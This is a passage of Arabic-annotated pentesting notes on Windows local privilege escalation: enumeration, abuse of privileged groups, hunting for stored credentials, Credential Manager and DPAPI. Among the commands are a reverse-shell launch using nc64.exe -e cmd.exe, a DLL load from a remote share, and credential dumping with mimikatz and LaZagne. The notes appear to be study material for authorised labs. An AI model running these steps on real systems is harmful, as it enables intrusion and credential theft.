# 🪟 Windows Local Privilege Escalation – Notes

> 📝 نوتة شاملة للـ Windows Local Privilege Escalation: كل تكنيك معاه شرح بالعربي لفكرته، الأوامر، والأدوات (بادج GitHub فوق كل أداة).
> ⚠️ للاستخدام في اللابات والاختبارات المصرّح بيها فقط.
> 💡 الرسومات المكتوبة بـ `mermaid`: في Notion دوس على الـ code block واختار **Preview** عشان تتحول لرسمة.

---

# 🧭 0. المنهجية (Methodology)

```mermaid
flowchart TD
    A[Shell كـ low-priv user] --> B[Enumeration: whoami /all + systeminfo]
    B --> C{عندك Privilege خطير؟<br/>SeImpersonate / SeBackup / SeDebug ...}
    C -- أيوه --> P[Token Privilege Abuse<br/>Potatoes / reg save ...]
    C -- لأ --> D{Credentials متخزنة؟<br/>History / Unattend / Vault / DPAPI}
    D -- أيوه --> R[runas / Login بالـ creds]
    D -- لأ --> E{Misconfiguration؟<br/>Services / Tasks / Registry / DLL}
    E -- أيوه --> S[Service / Task / DLL Hijack]
    E -- لأ --> F{Patches ناقصة؟}
    F -- أيوه --> K[Kernel / Known CVE Exploit]
    P --> Z[NT AUTHORITY\SYSTEM]
    R --> Z
    S --> Z
    K --> Z
```

📌 **الشرح:** الترتيب ده من الأسرع والأأمن للأخطر: الأول شوف الـ privileges بتاعتك، بعدين دوّر على باسوردات متخزنة، بعدين الـ misconfigurations، وآخر حاجة الـ kernel exploits (ممكن توقّع الجهاز BSOD).

![أماكن الـ privesc الأربعة](images/diag-lpe-methodology.png)
*من shell عادي (`whoami /all` و `systeminfo` و winPEAS / PrivescCheck) دوّر في 4 أماكن بالترتيب: **Credentials** ← **Token privileges** ← **Misconfigurations** (services و registry و tasks و DLLs) ← **Missing patches** كآخر حل.*

## 📖 نظرية سريعة لازم تفهمها

### Access Tokens

كل process أو thread شغال بـ **Access Token** فيه: الـ SID بتاع اليوزر، الـ SIDs بتاعة الجروبات، الـ **Privileges**، والـ **Integrity Level**. ويندوز بيقارن الـ token ده بالـ ACL بتاع أي object عشان يقرر تقدر توصله ولا لأ.
- **Primary Token:** مرتبط بالـ process.
- **Impersonation Token:** thread بياخد هوية يوزر تاني مؤقتًا (زي سيرفر بيخدم client) — ده أساس الـ Potatoes و SeImpersonate.

### ACLs (DACL / SACL / ACE)

كل object (ملف، service، registry key، process) ليه **Security Descriptor** فيه:
- **DACL:** قائمة **ACEs** بتقول مين مسموح / ممنوع يعمل إيه. لو الـ DACL مش موجودة خالص = أي حد يعمل أي حاجة.
- **SACL:** بيحدد إيه اللي يتسجل في الـ audit logs.
- **Owner:** صاحب الـ object يقدر دايمًا يغيّر الـ DACL.

### Integrity Levels

| المستوى | مين |
|---|---|
| **System** | الـ services والـ kernel (`NT AUTHORITY\SYSTEM`) |
| **High** | أدمن بعد ما يعدّي UAC ("Run as administrator") |
| **Medium** | اليوزرز العاديين + الأدمن قبل UAC (الافتراضي) |
| **Low** | sandbox (زي tabs المتصفح) |
| **Untrusted** | anonymous |

📌 **الشرح:** process بـ integrity أقل **مينفعش يكتب** على object بـ integrity أعلى حتى لو الـ DACL بيسمح (Mandatory Integrity Control). عشان كده الأدمن على Medium محتاج UAC bypass عشان يوصل High.

---

# 1️⃣ Basic Enumeration

## النظام

```powershell
systeminfo                                   # الإصدار، الـ build، الـ architecture، الـ hotfixes
[Environment]::Is64BitOperatingSystem        # 64-bit ولا لأ
Get-HotFix | sort InstalledOn                # الـ patches المتسطبة
wmic qfe get Caption,Description,HotFixID,InstalledOn
hostname
```

📌 **الشرح:** `systeminfo` أهم أمر — بيقولك نسخة الويندوز والـ build والـ patches، ومنه تعرف لو فيه kernel exploit ممكن. الـ architecture مهمة عشان تختار نسخة الأداة الصح (x86 / x64).

## اليوزر الحالي

```powershell
whoami
whoami /all          # اليوزر + الجروبات + الـ privileges + الـ Integrity Level
```

📌 **الشرح:** `whoami /all` بيجمع `/user` و `/groups` و `/priv` في أمر واحد. خلي بالك من سطر **Mandatory Label**: لو `Medium` وإنت في جروب Administrators ← UAC شغال ومحتاج UAC bypass.

## البيئة والملفات التنفيذية

```powershell
set                       # كل الـ environment variables (cmd)
Get-ChildItem Env:        # نفس الحاجة في PowerShell
echo %PATH%               # قيمة متغير معيّن
where <EXE NAME>          # مكان ملف تنفيذي
help dir                  # الـ documentation بتاعة أمر
```

📌 **الشرح:** الـ `PATH` مهم في **DLL Hijacking**: لو فيه فولدر في الـ PATH إنت تقدر تكتب فيه، ممكن تحط فيه DLL خبيثة.

## الشبكة

```powershell
ipconfig /all
route print
arp -a
netstat -ano                       # البورتات المفتوحة + الـ PID
netsh advfirewall show allprofiles
```

📌 **الشرح:** `netstat -ano` بيكشف خدمات شغالة على `127.0.0.1` بس (مش ظاهرة من برة) — ممكن تكون خدمة ضعيفة شغالة كـ SYSTEM تعمل لها port forward وتستغلها.

## الحماية

```powershell
Get-MpComputerStatus | select AntivirusEnabled,RealTimeProtectionEnabled,IsTamperProtected
Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections
$ExecutionContext.SessionState.LanguageMode        # FullLanguage ولا ConstrainedLanguage
reg query "HKLM\Software\Policies\Microsoft Services\AdmPwd" /v AdmPwdEnabled   # LAPS
```

📌 **الشرح:** قبل ما ترفع أدوات اعرف إيه اللي هيقابلك: Defender شغال؟ فيه AppLocker بيمنع exe من فولدرات معيّنة؟ PowerShell في **Constrained Language Mode** (مش هتقدر تستخدم .NET والـ scripts الكبيرة)؟ LAPS شغال (باسورد الـ Local Admin مختلف لكل جهاز)؟

## إعدادات حماية الـ Credentials والـ Logging

```powershell
# WDigest – لو 1 الباسوردات بتتخزن clear text في LSASS
reg query HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential

# LSA Protection – لو 1 أو 2 LSASS شغال كـ PPL (mimikatz مش هيقدر يقراه بسهولة)
reg query HKLM\SYSTEM\CurrentControlSet\Control\LSA /v RunAsPPL

# Credential Guard – لو 1 أو 2 الـ secrets معزولة في VBS
reg query HKLM\SYSTEM\CurrentControlSet\Control\LSA /v LsaCfgFlags

# Cached Domain Credentials – عدد الـ logons المتخزنة (DCC2 hashes)
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v CachedLogonsCount

# الـ Audit والـ Event Forwarding
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager

# PowerShell Logging
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription     # OutputDirectory = فين الـ transcripts
```

📌 **الشرح:**
- **WDigest = 1** ← لما تبقى SYSTEM، `sekurlsa::logonpasswords` هيطلّع الباسوردات **clear text**.
- **RunAsPPL / Credential Guard** ← سحب الـ credentials من LSASS هيبقى أصعب بكتير، فركّز على طرق تانية (SAM، DPAPI).
- **CachedLogonsCount** ← عدد يوزرز الدومين اللي الـ hash بتاعهم (DCC2 – hashcat `2100`) متخزن على الجهاز عشان يقدروا يعملوا login من غير DC.
- **WEF** ← الـ logs بتتبعت لسيرفر مركزي، فأي حاجة تعملها هتتشاف حتى لو مسحت الـ logs المحلية.
- **Transcription / ScriptBlockLogging** ← كل أوامر PowerShell بتتسجل. والعكس: ملفات الـ transcripts القديمة ممكن يكون فيها باسوردات الأدمنز.

## الـ Drives والـ Proxy

```powershell
Get-PSDrive -PSProvider FileSystem                                 # كل الـ drives (فيه D: أو network drive؟)
wmic logicaldisk get caption,description,providername
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings" | findstr /i "Proxy"
```

📌 **الشرح:** drives تانية أو network shares متوصلة غالبًا فيها backups وملفات إعداد. إعدادات الـ proxy مهمة عشان تعرف الـ reverse shell هيطلع إزاي.

> 🧪 **مثال تطبيقي:** webshell على `WEB01`: `whoami /all` ← `iis apppool\defaultapppool` و **SeImpersonatePrivilege = Enabled** ← `systeminfo` ← Windows Server 2019 x64 ← `netstat -ano` ← SQL على `127.0.0.1:1433`. أسرع طريق هنا قسم 6️⃣ (Potato) قبل أي حاجة تانية.

---

# 2️⃣ Users, Groups & Permissions

![جروبات خطوة واحدة من الأدمن](images/diag-lpe-groups.png)
*جروبات مش "Administrators" بس بتوصّلك له: **Backup Operators** (SAM / NTDS)، **Server Operators** (services)، **DnsAdmins** (DLL في `dns.exe`)، **Print Operators** (drivers)، **Event Log Readers** (باسوردات في الـ logs)، **Hyper-V Admins**، **Account Operators**.*

```powershell
whoami /groups                       # جروباتي
whoami /priv                         # الـ privileges بتاعتي
net accounts                         # الـ password / lockout policy
net user                             # اليوزرز المحليين
net user <USERNAME>                  # تفاصيل يوزر
Get-LocalUser                        # اليوزرز المحليين (PowerShell)
Get-LocalGroup                       # الجروبات المحلية
Get-LocalGroupMember Administrators  # أعضاء جروب
wmic useraccount get domain,name,sid # اليوزرز والـ SIDs
qwinsta                              # الـ sessions المفتوحة على الجهاز
```

📌 **الشرح:** بتعرف مين الأدمنز، ومين عامل login دلوقتي (`qwinsta`) — لو أدمن عامل login وإنت بقيت SYSTEM تقدر تسحب الـ credentials بتاعته من الذاكرة.

```powershell
Get-ChildItem C:\Users -Force                 # الـ home folders (تقدر تدخل فولدر يوزر تاني؟)
Get-Clipboard                                 # محتوى الـ clipboard (ساعات فيه باسورد لسه متنسخ)
```

## الجروبات المميزة (Privileged Groups)

لو اليوزر بتاعك في جروب من دول، غالبًا عندك طريق مباشر لـ SYSTEM أو Admin:

| الجروب | ليه خطير | الاستغلال |
|---|---|---|
| **Administrators** | أدمن محلي | UAC bypass ← High ← SYSTEM (قسم "From Admin / High to SYSTEM") |
| **Backup Operators** | معاهم SeBackup و SeRestore | سحب SAM / SYSTEM / NTDS.dit (القسم 6) |
| **Server Operators** | يقدروا يعدّلوا ويشغّلوا services (على الـ DC) | `sc config <svc> binPath=` ← SYSTEM |
| **Print Operators** | معاهم SeLoadDriverPrivilege | تحميل driver فيه ثغرة |
| **DnsAdmins** | يقدروا يحددوا DLL تتحمّل في خدمة DNS (SYSTEM على الـ DC) | `dnscmd <DC> /config /serverlevelplugindll \\<IP>\share\evil.dll` وبعدين restart للـ DNS |
| **Event Log Readers** | يقروا الـ Security log | دوّر على أوامر فيها باسوردات (Event 4688 لو command line auditing شغال) |
| **Hyper-V Administrators** | تحكم كامل في الـ VMs | لو فيه DC متعمل virtual ← تاخد الـ disk بتاعه |
| **Account Operators** | يعدّلوا يوزرز وجروبات غير محمية | تغيير باسورد / إضافة لجروب |
| **Remote Management Users** | WinRM | وصول (مش privesc مباشر) |

```powershell
# Event Log Readers – دوّر على command lines فيها باسوردات
wevtutil qe Security /rd:true /f:text /q:"*[System[(EventID=4688)]]" | findstr /i "/user /pass password"
```

📌 **الشرح:** بيقرا أحداث إنشاء process (4688) من الـ Security log ويدوّر فيها على كلمات زي `/user` و `password` — الأدمنز ساعات بيشغّلوا أوامر زي `net use \\server /user:admin P@ss`.

## صلاحيات الملفات (icacls)

```powershell
icacls <FILE>
icacls "C:\Program Files\MyApp\service.exe"
```

📌 **الشرح:** بيعرض مين ليه صلاحية على الملف. الرموز:

| الرمز | المعنى |
|---|---|
| `F` | Full Control |
| `M` | Modify (تعديل + حذف) |
| `W` | Write |
| `RX` | Read & Execute |
| `R` | Read |
| `(I)` | الصلاحية موروثة من الفولدر الأب |
| `(OI)` / `(CI)` | بتتورّث للملفات / للفولدرات اللي جوه |

🎯 **اللي بتدوّر عليه:** `BUILTIN\Users`, `Everyone`, `Authenticated Users` أو اليوزر بتاعك معاهم `F` أو `M` أو `W` على ملف بيتشغّل كـ SYSTEM.

## accesschk (Sysinternals)

[![Docs](https://img.shields.io/badge/Microsoft-Sysinternals%20AccessChk-0078D4?logo=microsoft)](https://learn.microsoft.com/en-us/sysinternals/downloads/accesschk)

```powershell
.\accesschk.exe /accepteula -uwcqv "Authenticated Users" *     # services أي يوزر يقدر يعدّلها
.\accesschk.exe /accepteula -uwdq "C:\Program Files\"          # فولدرات قابلة للكتابة
.\accesschk.exe /accepteula -kvuqsw hklm\System\CurrentControlSet\services   # registry keys للـ services قابلة للكتابة
```

📌 **الشرح:** أداة مايكروسوفت بتعرض الصلاحيات الفعلية على services وملفات وregistry. الـ flags: `-u` اخفي الأخطاء، `-w` اللي ليه write بس، `-c` services، `-k` registry، `-d` فولدرات، `-q` من غير banner، `-v` تفاصيل، `-s` recursive.

> 🧪 **مثال تطبيقي:** `whoami /groups` ← `BUILTIN\Backup Operators` ← من shell elevated: `reg save HKLM\SAM C:\Temp\sam` و `reg save HKLM\SYSTEM C:\Temp\system` ← `secretsdump.py -sam sam -system system LOCAL` ← hash الـ Administrator المحلي ← PtH. لو الجهاز **DC**: `diskshadow` + `robocopy /b` لـ `ntds.dit` ← كل hashes الدومين.

---

# 3️⃣ Hunting for Credentials (الباسوردات المتخزنة)

## البحث في الملفات

```powershell
Get-ChildItem -Path C:\Users\ -Include *.kdbx -File -Recurse -ErrorAction SilentlyContinue
Get-ChildItem -Path C:\Users\ -Include *.txt,*.ini,*.config,*.xml,*.ps1 -File -Recurse -ErrorAction SilentlyContinue
findstr /SIM /C:"password" *.txt *.ini *.config *.xml
```

📌 **الشرح:** بيدوّر على ملفات KeePass (`.kdbx`) وملفات نصية وإعدادات ممكن فيها باسوردات. `findstr /SIM` بيدوّر على كلمة password جوه الملفات (`S` recursive، `I` case-insensitive، `M` يطبع اسم الملف بس).

## PowerShell History و Transcripts

```powershell
Get-History                                              # history الـ session الحالية بس
(Get-PSReadlineOption).HistorySavePath                   # مكان ملف الـ history
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
Get-ChildItem C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt   # كل اليوزرز (محتاج صلاحية)
```

📌 **الشرح:** `Get-History` بيعرض أوامر الـ session الحالية بس، لكن **PSReadLine** بيحفظ كل الأوامر اللي اتكتبت في ملف دائم — الأدمنز كتير بيكتبوا باسوردات في أوامر زي `ConvertTo-SecureString` أو `net user`.

```powershell
Start-Transcript -Path "C:\Users\Public\Log.txt"
Stop-Transcript
```

📌 **الشرح:** الـ Transcript بيسجّل كل حاجة في الـ session (الأوامر + الـ output) في ملف. لو الأدمن مفعّلها بـ GPO، دوّر على ملفات الـ transcripts القديمة (غالبًا في `Documents` أو فولدر محدد في الـ policy).

## ملفات التسطيب (Unattend / Sysprep)

```powershell
type C:\Windows\Panther\Unattend.xml
type C:\Windows\Panther\Unattend\Unattend.xml
type C:\Windows\System32\Sysprep\sysprep.xml
type C:\Windows\System32\Sysprep\Unattend.xml
```

📌 **الشرح:** ملفات التسطيب الأوتوماتيكي ساعات بيتنسي فيها باسورد الـ Administrator (أحيانًا بـ Base64 بس، فك تشفيرها: `[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('<b64>'))`).

## Registry

```powershell
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" | findstr /i "DefaultUserName DefaultPassword AutoAdminLogon"
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /s | findstr /i "HostName UserName ProxyPassword"
reg query HKLM /f password /t REG_SZ /s
```

📌 **الشرح:**
- **Winlogon**: لو الـ AutoLogon مفعّل، الباسورد ممكن يكون متخزن clear text في `DefaultPassword`.
- **PuTTY**: الـ sessions المتخزنة ممكن فيها proxy passwords.
- آخر أمر بيدوّر في HKLM كله على كلمة password (بطيء وكتير النتائج).

## Wi-Fi

```powershell
netsh wlan show profiles
netsh wlan show profile name="<SSID>" key=clear
```

📌 **الشرح:** بيعرض باسوردات الـ Wi-Fi المتخزنة (السطر `Key Content`). محتاج admin عشان تشوف الـ key غالبًا.

## IIS / Web Configs

```powershell
type C:\inetpub\wwwroot\web.config
type C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
Get-ChildItem C:\inetpub -Include web.config,appsettings.json -Recurse -ErrorAction SilentlyContinue
```

📌 **الشرح:** ملفات إعداد المواقع غالبًا فيها **connection strings** لقواعد البيانات بباسوردات — وساعات الباسورد ده نفسه بتاع أدمن.

```powershell
C:\Windows\System32\inetsrv\appcmd.exe list apppool /text:*      # باسوردات الـ App Pools (processModel.password)
C:\Windows\System32\inetsrv\appcmd.exe list vdir /text:*         # باسوردات الـ Virtual Directories
```

📌 **الشرح:** لو IIS متسطب و `appcmd` شغال معاك، بيطلّع الـ credentials بتاعة الحسابات اللي الـ App Pools شغالة بيها **clear text** (غالبًا محتاج admin، بس جرّب).

## Saved PowerShell Credentials (Export-Clixml)

```powershell
Get-ChildItem C:\ -Include *.xml,*.cred -Recurse -ErrorAction SilentlyContinue | Select-String "System.Management.Automation.PSCredential" -List
$cred = Import-Clixml -Path C:\Scripts\creds.xml
$cred.GetNetworkCredential().Password
```

📌 **الشرح:** السكريبتات كتير بتحفظ credentials بـ `Export-Clixml` (متشفرة بـ DPAPI بتاع اليوزر اللي عملها). لو إنت نفس اليوزر (أو معاك الـ master key بتاعه)، `Import-Clixml` بيفكها وبتطلّع الباسورد clear text.

## RDP

```powershell
reg query "HKCU\Software\Microsoft\Terminal Server Client\Servers" /s          # السيرفرات اللي اتعمل لها RDP + اليوزر
Get-ChildItem C:\Users\*\Documents\*.rdp -ErrorAction SilentlyContinue
type "$env:LOCALAPPDATA\Microsoft\Remote Desktop Connection Manager\RDCMan.settings"
```

📌 **الشرح:** بيعرض الأجهزة اللي اليوزر اتصل بيها بـ RDP واسم اليوزر اللي استخدمه. **RDCMan** (أداة إدارة RDP) بيحفظ ملفات `.rdg` فيها باسوردات متشفرة بـ DPAPI ← `SharpDPAPI.exe rdg`.

## الأوامر اللي اتشغلت مؤخرًا (RunMRU)

```powershell
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

📌 **الشرح:** كل اللي اليوزر كتبه في نافذة **Run** (`Win + R`) — ساعات فيها أوامر بـ credentials أو مسارات shares.

## Sticky Notes

```powershell
type "$env:LOCALAPPDATA\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite"
```

📌 **الشرح:** الناس بتكتب باسوردات في Sticky Notes. الملف قاعدة بيانات SQLite — افتحه بـ `sqlite3` أو دوّر جواه بـ `findstr`.

## SAM & SYSTEM Backups

```powershell
dir C:\Windows\repair\SAM, C:\Windows\repair\SYSTEM -ErrorAction SilentlyContinue
dir C:\Windows\System32\config\RegBack\ -ErrorAction SilentlyContinue
```

📌 **الشرح:** نسخ احتياطية قديمة من الـ SAM والـ SYSTEM. لو تقدر تقراها ← `secretsdump` (زي SeBackup) وتاخد hashes اليوزرز المحليين.

## GPP Passwords (Group Policy Preferences)

```powershell
Get-ChildItem "C:\ProgramData\Microsoft\Group Policy\History" -Include Groups.xml,Services.xml,ScheduledTasks.xml,DataSources.xml,Drives.xml -Recurse -ErrorAction SilentlyContinue | Select-String cpassword
findstr /S /I cpassword \\<DOMAIN>\SYSVOL\<DOMAIN>\Policies\*.xml
```

```bash
gpp-decrypt "<cpassword>"
```

📌 **الشرح:** زمان كان ممكن تحدد باسوردات (Local Admin، services، tasks) في GPO عن طريق **Group Policy Preferences**، وكانت بتتخزن في XML متشفرة بـ AES **بمفتاح مايكروسوفت نشرته علنًا**. أي `cpassword` تلاقيه (في SYSVOL أو نسخة الـ cache على الجهاز) بيتفك فورًا بـ `gpp-decrypt`.

## Cloud Credentials

```powershell
type $env:USERPROFILE\.aws\credentials
dir $env:USERPROFILE\.azure\                            # msal_token_cache / accessTokens.json
dir $env:APPDATA\gcloud\                                # credentials.db / access_tokens.db
```

📌 **الشرح:** الـ CLI بتاع AWS و Azure و GCP بيحفظ keys و tokens في ملفات في فولدر اليوزر — ممكن توصلك لـ cloud بالكامل.

## SSH Keys

```powershell
dir $env:USERPROFILE\.ssh\
reg query HKCU\Software\OpenSSH\Agent\Keys
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys
```

📌 **الشرح:** private keys في `.ssh`. الـ **ssh-agent** بتاع ويندوز بيخزّن الـ keys اللي اتضافت ليه في الـ registry متشفرة بـ DPAPI (تتفك لو إنت نفس اليوزر).

## OpenVPN / Wi-Fi / Browsers

```powershell
reg query HKCU\Software\OpenVPN-GUI\configs /s          # باسوردات متشفرة بـ DPAPI
dir "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data"
dir "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Login Data"
dir "$env:APPDATA\Mozilla\Firefox\Profiles\"
```

📌 **الشرح:** المتصفحات بتخزّن الباسوردات المحفوظة في قواعد بيانات SQLite متشفرة. التفاصيل الكاملة والأدوات في قسم **Browser Credentials Extraction** تحت.

## Recycle Bin

```powershell
Get-ChildItem -Force -Recurse 'C:\$Recycle.Bin' -ErrorAction SilentlyContinue
(New-Object -ComObject Shell.Application).Namespace(10).Items() | select Name,Path
```

📌 **الشرح:** ملفات اتمسحت ولسه في سلة المهملات — ساعات ملفات إعداد أو backups فيها باسوردات.

## Alternate Data Streams (ADS)

```powershell
dir /r C:\Users\<USER>\Desktop
Get-Item C:\path\file.txt -Stream *
Get-Content C:\path\file.txt -Stream secret
```

📌 **الشرح:** NTFS بيسمح لأي ملف يبقى فيه "streams" مخفية جنب المحتوى الأساسي (`file.txt:secret`). `dir` العادي مش بيعرضها — `dir /r` بيعرضها. بتظهر كتير في الـ CTFs.

## Leaked Credentials في Git Repos

```powershell
Get-ChildItem C:\ -Directory -Filter .git -Recurse -Force -ErrorAction SilentlyContinue
cd C:\Projects\App
git log --oneline
git log -p | Select-String -Pattern "password|secret|token|apikey" -Context 2
git show <COMMIT>
```

📌 **الشرح:** المطورين ساعات بيرفعوا باسورد في commit وبعدين يمسحوه في commit بعده — بس الباسورد **لسه موجود في الـ history**. `git log -p` بيعرض كل التغييرات في كل commit.

## Hardcoded Credentials (Decompiling)

[![GitHub](https://img.shields.io/badge/GitHub-dnSpyEx%2FdnSpy-181717?logo=github)](https://github.com/dnSpyEx/dnSpy)
[![GitHub](https://img.shields.io/badge/GitHub-java--decompiler%2Fjd--gui-181717?logo=github)](https://github.com/java-decompiler/jd-gui)

```powershell
Get-ChildItem C:\ -Include *.exe,*.dll,*.jar,*.config -Recurse -ErrorAction SilentlyContinue | ?{ $_.FullName -notmatch 'Windows|Program Files' }
```

📌 **الشرح:** برامج custom (خصوصًا **.NET** و **Java**) كتير بيبقى فيها باسوردات مكتوبة جوه الكود (connection strings، API keys). الـ .NET والـ Java بيتعمل لهم decompile لكود مقروء تقريبًا زي الأصلي:
- **dnSpy** لملفات .NET (`.exe` / `.dll`) — افتح الملف ودوّر على `password` أو `connectionString`.
- **JD-GUI** لملفات Java (`.jar` / `.class`).

## Credentials في ذاكرة الـ Processes

[![Docs](https://img.shields.io/badge/Microsoft-Sysinternals%20ProcDump-0078D4?logo=microsoft)](https://learn.microsoft.com/en-us/sysinternals/downloads/procdump)

```powershell
.\procdump64.exe -accepteula -ma <PID> C:\Users\Public\app.dmp
strings64.exe C:\Users\Public\app.dmp | findstr /i "password"
```

📌 **الشرح:** برامج زي FTP clients أو أدوات إدارة بتفضل شايلة الباسورد في الذاكرة وهي شغالة. لو الـ process بتاعك (نفس اليوزر)، تعمل له dump وتدوّر جواه.

## مراقبة الـ Command Lines

```powershell
$old = Get-CimInstance Win32_Process | select -ExpandProperty CommandLine
while ($true) {
  $p = Get-CimInstance Win32_Process | select -ExpandProperty CommandLine
  Compare-Object -ReferenceObject $old -DifferenceObject $p | ?{ $_.SideIndicator -eq '=>' } | select -ExpandProperty InputObject
  $old = $p; Start-Sleep 1
}
```

📌 **الشرح:** بيراقب كل process جديد كل ثانية ويطبع الـ command line بتاعه. لو فيه task أو script بيشغّل حاجة بباسورد في الـ arguments (`net use ... /user:admin Pass`) هتمسكه.

## SCCM Network Access Account

[![GitHub](https://img.shields.io/badge/GitHub-Mayyhem%2FSharpSCCM-181717?logo=github)](https://github.com/Mayyhem/SharpSCCM)

```powershell
.\SharpSCCM.exe local secrets -m wmi       # محتاج admin محلي
```

📌 **الشرح:** الأجهزة اللي عليها SCCM client بتخزّن **Network Access Account** (حساب دومين) متشفر بـ DPAPI بتاع الجهاز في WMI. غالبًا الحساب ده عنده صلاحيات أوسع مما المفروض.

## أدوات بتدوّر على الباسوردات أوتوماتيك

[![GitHub](https://img.shields.io/badge/GitHub-AlessandroZ%2FLaZagne-181717?logo=github)](https://github.com/AlessandroZ/LaZagne)
[![GitHub](https://img.shields.io/badge/GitHub-Arvanaghi%2FSessionGopher-181717?logo=github)](https://github.com/Arvanaghi/SessionGopher)
[![GitHub](https://img.shields.io/badge/GitHub-SnaffCon%2FSnaffler-181717?logo=github)](https://github.com/SnaffCon/Snaffler)

```powershell
.\LaZagne.exe all                                   # متصفحات، Wi-Fi، mail، DBs، sysadmin tools ...
. .\SessionGopher.ps1; Invoke-SessionGopher -Thorough   # PuTTY / WinSCP / RDP / FileZilla sessions
.\Snaffler.exe -s -o snaffler.log                   # ملفات حساسة في الـ shares
```

📌 **الشرح:**
- **LaZagne:** بيطلّع الباسوردات المحفوظة من عشرات البرامج مرة واحدة.
- **SessionGopher:** متخصص في الـ sessions المحفوظة لأدوات الاتصال عن بعد.
- **Snaffler:** بيلف على الـ shares ويدوّر على ملفات شكلها فيها credentials (config، keys، scripts).

> 🧪 **مثال تطبيقي:** `type (Get-PSReadlineOption).HistorySavePath` ← سطر فيه `ConvertTo-SecureString '<password>' -AsPlainText -Force` ليوزر `svc_backup` ← `runas /user:corp\svc_backup cmd` ← `svc_backup` أدمن على الجهاز. أو `C:\Windows\Panther\Unattend.xml` فيه `<AdministratorPassword>` بالـ base64 ← local admin.

---

# 4️⃣ Credential Manager & Windows Vault

![Credential Manager و DPAPI](images/diag-lpe-credman.png)
*(1) `cmdkey /list` بيوريك المتخزّن من غير الـ secret ← (2) كل blob متشفّر بـ masterkey معيّن ← (3) الـ masterkey بيتفك بباسورد اليوزر / الـ NT hash / `/rpc` للـ DC / الـ domain backup key ← (4) SharpDPAPI أو `dpapi::cred` ← plaintext.*

```powershell
cmdkey /list                                              # الـ credentials المتخزنة
cmdkey /add:MyServer /user:MyUser /pass:MyPassword        # إضافة
cmdkey /delete:MyServer                                   # حذف
vaultcmd /list                                            # الـ vaults
vaultcmd /listcreds:"Web Credentials" /all                # محتوى vault
vaultcmd /listcreds:"Windows Credentials" /all
```

📌 **الشرح:** **Credential Manager** هو المكان اللي ويندوز بيحفظ فيه باسوردات (RDP، network shares، مواقع). `cmdkey /list` بيعرض **أسماء** الـ credentials بس مش الباسوردات — بس ده كفاية للاستغلال:

```powershell
runas /savecred /user:<DOMAIN\Administrator> "C:\Users\Public\nc64.exe <IP> <PORT> -e cmd.exe"
```

📌 **الشرح:** لو `cmdkey /list` فيه credential لأدمن، `runas /savecred` بيستخدمها من غير ما تعرف الباسورد وبيشغّل الأمر بصلاحياته.

```text
mimikatz # vault::list
mimikatz # vault::cred /patch
```

📌 **الشرح:** لعرض محتوى الـ vault (بما فيه الباسوردات) — المحتوى متشفّر بـ **DPAPI** (القسم الجاي).

> 🧪 **مثال تطبيقي:** `cmdkey /list` ← `Target: Domain:interactive=WS01\Administrator` (اتحفظ قبل كده بـ `runas /savecred`) ← `runas /savecred /user:WS01\Administrator "cmd.exe /c <command>"` ← الأمر اشتغل كأدمن **من غير ما نعرف الباسورد**. ولو عايز الباسورد نفسه: `SharpDPAPI.exe credentials /rpc` من session اليوزر.

---

# 5️⃣ DPAPI (Data Protection API)

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FSharpDPAPI-181717?logo=github)](https://github.com/GhostPack/SharpDPAPI)
[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)

## الفكرة

**DPAPI** مكوّن جوه ويندوز بيستخدمه أي برنامج عايز يخزّن بيانات حساسة متشفرة (Chrome، Edge، Outlook، Credential Manager، Wi-Fi، الـ certificates، باسوردات RDP). البيانات متشفرة بمفاتيح مرتبطة بباسورد اليوزر، فلو جبت المفتاح تقدر تفك **كل** حاجة.

```mermaid
flowchart TD
    PW[باسورد اليوزر / NTLM hash] --> PK[Pre-Key - SHA1]
    PK --> MK[Master Key<br/>Protect\SID\GUID]
    DBK[Domain Backup Key<br/>على الـ DC - مبيتغيرش] -. نسخة احتياطية .-> MK
    MK --> BLOB[DPAPI Blob<br/>Credentials / Vault / Chrome ...]
    BLOB --> SECRET[الباسورد / البيانات]
```

📌 **شرح الرسمة:**
1. من باسورد اليوزر (أو الـ NTLM hash لو يوزر دومين) بيتعمل **Pre-Key** (SHA1).
2. الـ Pre-Key بيشفّر الـ **Master Keys** — كل Master Key ليه GUID ومتخزن في `Protect\{SID}\`.
3. الـ Master Key هو اللي بيشفّر البيانات الفعلية (**Blobs**). كل blob بيبدأ بـ `01 00 00 00` وجوه الـ header بتاعه الـ GUID بتاع الـ Master Key اللي شفّره.
4. في الدومين، كل Master Key ليه نسخة متشفرة بـ **Domain Backup Key** المتخزن على الـ DC. المفتاح ده **مبيتغيرش أبدًا** ← اللي يوصل للـ DC يقدر يفك Master Keys كل اليوزرز في الدومين.

🎯 **ليه ده مهم؟** لو معاك باسورد أو hash اليوزر تقدر:
- تفك أي بيانات DPAPI بتاعته **offline** من غير ما تكلم أي API.
- تعمل crack للباسورد offline عن طريق محاولة توليد DPAPI key صحيح.

## أماكن الملفات

```powershell
# Master Keys
